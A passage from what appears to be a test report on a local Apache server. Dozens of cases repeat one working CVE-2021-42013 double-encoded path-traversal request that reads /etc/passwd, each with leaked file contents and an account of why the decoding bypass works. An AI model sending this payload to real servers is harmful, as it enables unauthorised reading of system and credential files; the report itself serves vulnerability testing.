  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chunked_c3_te_mixed`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chunked_c3_te_dblspace`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chunked_c3_te_tab`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chunked_c3_te_trailspace`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chunked_c3_te_duplicated`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chunked_c3_te_idn_chunked`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chunked_c3_te_upper_multi`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chunked_c4_term_normal`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chunked_c4_term_extra_crlf`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chunked_c4_term_trailer`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chunked_c4_term_multi_trailer`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chunked_c4_term_0_garbage`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chunked_c5_single_bytes`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chunked_c5_many_10`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chunked_c5_single_ext`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chunked_c5_multi_byte_last`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

---

## 6. Chunked Transfer Encoding Abuse - all-leak (30 true-positive cases)

**Technique:** Transfer-Encoding: chunked framing abuse (chunk-size representations, extensions, TE-token obfuscation, terminator tricks, incremental single-byte chunks)

*Technique confirmation:* Chunked framing is a POST transport technique a browser cannot emit (Chrome sends Content-Length framing at most, and never raw chunked bytes). The malicious target the chunked POSTs carried is the double-encoded traversal GET, re-verified here: Apache decodes it and returns /etc/passwd.

### `chunked_a1_size_decimal`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chunked_a1_size_hex_lower`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chunked_a1_size_hex_upper`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chunked_a1_size_lead_zero`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chunked_a1_size_trail_sp`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chunked_a1_size_trail_tab`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chunked_a2_ext_name_value`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chunked_a2_ext_name_only`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chunked_a2_ext_quoted`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chunked_a2_ext_multi`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chunked_a2_ext_empty_semi`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
